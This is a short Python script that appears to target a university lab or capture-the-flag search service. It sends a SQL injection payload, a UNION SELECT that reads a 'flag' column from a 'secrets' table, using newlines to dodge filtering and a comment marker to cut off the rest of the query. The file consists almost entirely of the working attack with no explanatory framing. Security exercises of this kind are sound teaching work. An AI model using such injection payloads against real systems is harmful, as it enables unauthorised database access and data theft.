import json
import time
import requests

BASE_URL = "http://cns-test.idlab.uantwerpen.be:50010/search"


def probe(label, payload, delay=1.0, timeout=6):
    try:
        r = requests.get(
            BASE_URL, params={"q": payload},
            headers={"Connection": "close"}, timeout=timeout,
        )
        print(f"=== {label} -> Status {r.status_code} ===")
        try:
            data = r.json()
            print(json.dumps(data, indent=2, ensure_ascii=False))
            return data
        except ValueError:
            print(r.text[:500])
            return None
    except requests.RequestException as exc:
        print(f"{label} -> Fout: {exc}")
        return None
    finally:
        time.sleep(delay)


probe(
    "secrets_flag",
    "__x__'\nUNION\nSELECT\nid,\nflag\nFROM\nsecrets--",
)